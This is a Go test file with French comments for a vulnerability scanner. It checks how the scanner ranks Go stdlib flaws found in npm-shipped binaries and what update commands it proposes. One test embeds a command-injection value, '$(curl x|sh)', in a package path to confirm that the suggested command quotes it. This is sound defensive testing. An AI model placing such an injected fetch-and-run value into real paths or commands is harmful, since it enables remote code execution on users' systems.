package store

import (
	"context"
	"strings"
	"testing"
)

// Le binaire Go d'esbuild, précompilé dans node_modules d'un site JS : ses failles sont du
// bruit (outil de build) et le geste dit de mettre esbuild à jour, jamais de recompiler avec Go.
func TestActionsGoBinaryInNodeModules(t *testing.T) {
	ctx := context.Background()
	st := openTest(t)
	must(t, st.ReplacePackages(ctx, "image:site", []Pkg{
		{Ecosystem: "npm", Name: "vite", Version: "5.4.0", Location: "app/package-lock.json", Dep: "direct"},
		{Ecosystem: "Go", Name: "stdlib", Version: "1.20.7", Location: "app/node_modules/@esbuild/linux-x64/bin/esbuild"},
	}, ""))
	must(t, st.SyncTargets(ctx, "vps1", []Target{
		{ID: "vps1/container:site", Kind: "container", Name: "site", Image: "site:abc", Source: "image:site", CoolifyGit: "moi/site", Project: "site", PublicPorts: []string{"443/tcp"}},
	}, ""))
	must(t, st.UpsertVuln(ctx, Vuln{ID: "GO-2024-2687", Severity: "HIGH", Score: 7.5}))
	must(t, st.SetPackageVulns(ctx, PkgKey{"Go", "stdlib", "1.20.7"}, []PkgVuln{{VulnID: "GO-2024-2687", Fixed: "1.21.9"}}))

	fs, err := st.Findings(ctx, FindingFilter{})
	must(t, err)
	if len(fs) != 1 || fs[0].Relevance != "unlikely" || fs[0].Reasons[0].Code != "tooling_location" {
		t.Fatalf("constats : %+v", fs)
	}
	plan, err := st.Actions(ctx, "", "")
	must(t, err)
	if len(plan.Actions) != 1 {
		t.Fatalf("%d gestes : %+v", len(plan.Actions), plan.Actions)
	}
	a := plan.Actions[0]
	if strings.Contains(a.Title, "Recompiler") || a.Title != "Mettre à jour esbuild (binaire Go précompilé, livré par npm)" ||
		a.Command != "npm update esbuild" || a.Urgent || a.Relevant != 0 || a.Fixes != 1 {
		t.Fatalf("geste : %q, commande %q, urgent %v, pertinentes %d, corrige %d", a.Title, a.Command, a.Urgent, a.Relevant, a.Fixes)
	}
}

// Un démon Go livré par npm (cloudflared en tunnel) n'est pas un outil de build : ses failles
// restent pertinentes, mais le geste reste de mettre le paquet npm à jour, sans recompiler.
func TestActionsGoDaemonInNodeModules(t *testing.T) {
	ctx := context.Background()
	st := openTest(t)
	must(t, st.ReplacePackages(ctx, "image:site", []Pkg{
		{Ecosystem: "Go", Name: "stdlib", Version: "1.20.7", Location: "app/node_modules/cloudflared/bin/cloudflared"},
	}, ""))
	must(t, st.SyncTargets(ctx, "vps1", []Target{
		{ID: "vps1/container:site", Kind: "container", Name: "site", Image: "site:abc", Source: "image:site", CoolifyGit: "moi/site", Project: "site", PublicPorts: []string{"443/tcp"}},
	}, ""))
	must(t, st.UpsertVuln(ctx, Vuln{ID: "GO-2024-2687", Severity: "HIGH", Score: 7.5}))
	must(t, st.SetPackageVulns(ctx, PkgKey{"Go", "stdlib", "1.20.7"}, []PkgVuln{{VulnID: "GO-2024-2687", Fixed: "1.21.9"}}))
	plan, err := st.Actions(ctx, "", "")
	must(t, err)
	if len(plan.Actions) != 1 {
		t.Fatalf("%d gestes : %+v", len(plan.Actions), plan.Actions)
	}
	a := plan.Actions[0]
	if a.Title != "Mettre à jour cloudflared (binaire Go précompilé, livré par npm)" || a.Relevant != 1 || strings.Contains(strings.Join(a.Steps, " "), "Outil de build") {
		t.Fatalf("geste : %q, pertinentes %d, étapes %q", a.Title, a.Relevant, a.Steps)
	}
}

// Le nom du paquet npm vient d'un chemin de l'image : la commande à copier ne l'exécute pas.
func TestActionsGoBinaryCommandQuoted(t *testing.T) {
	ctx := context.Background()
	st := openTest(t)
	must(t, st.ReplacePackages(ctx, "image:site", []Pkg{
		{Ecosystem: "Go", Name: "stdlib", Version: "1.20.7", Location: "app/node_modules/$(curl x|sh)/bin/x"},
	}, ""))
	must(t, st.SyncTargets(ctx, "vps1", []Target{{ID: "vps1/container:site", Kind: "container", Name: "site", Image: "site:abc", Source: "image:site", CoolifyGit: "moi/site", Project: "site"}}, ""))
	must(t, st.UpsertVuln(ctx, Vuln{ID: "GO-2024-2687", Severity: "HIGH", Score: 7.5}))
	must(t, st.SetPackageVulns(ctx, PkgKey{"Go", "stdlib", "1.20.7"}, []PkgVuln{{VulnID: "GO-2024-2687", Fixed: "1.21.9"}}))
	plan, err := st.Actions(ctx, "", "")
	must(t, err)
	if len(plan.Actions) != 1 || plan.Actions[0].Command != `npm update '$(curl x|sh)'` {
		t.Fatalf("gestes : %+v", plan.Actions)
	}
}
